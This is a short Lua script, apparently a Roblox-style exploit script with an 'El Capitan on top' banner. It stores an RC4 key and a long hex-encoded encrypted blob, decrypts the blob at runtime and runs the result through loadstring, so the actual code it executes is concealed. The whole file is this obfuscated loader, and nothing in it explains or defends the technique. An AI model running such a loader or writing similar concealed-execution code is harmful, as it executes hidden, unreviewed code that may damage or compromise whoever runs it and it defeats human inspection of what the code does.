--[[ ⚓ El Capitan on top ]]
local k="074081a2bb07495c68198fd0f0b82a6d56ba857bd2872f4cbc055ff1602ba80f"
local d="e289ffb7d252ad289addba2b20f2284edd27e1c4f3f3f58fa5c0fcb68ab62923144c08f5aa1fc11da204976ec447bbd5ba644f44378d414e171c2eb4d4cf99366403071dba533398f3b4318a223737d471b4b73cd06e692ffa4b625d1e892cc82378f9731bf0dab35efbe607448bbdb09eba477cc0a1aca59ad16042d3b040a230f89c873d52d42f147f5178d11e74d43ffe944119a66b1a3e3ae46b13798112bc796db55ca46ecf4732c7a45af64e7773602280351ae6418c0220942328ccb958d08e1d8d4b9cb3d6fe0d15b781b478cc789721a4e666ec4543e867bbec243c08d9f7080faf69b28b09b934ee9e0016f41e33d0eb42ffb5c0bbfec4b5c529a448cddecde0e55a7b6c60ece348a27b35eb635e613aaf7508be47ad34d51a58b60077265076bb4e353630e933d6b1737229b888c96f0a456b6abc714208054b9741a2b5e2ec150dde066ff3"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
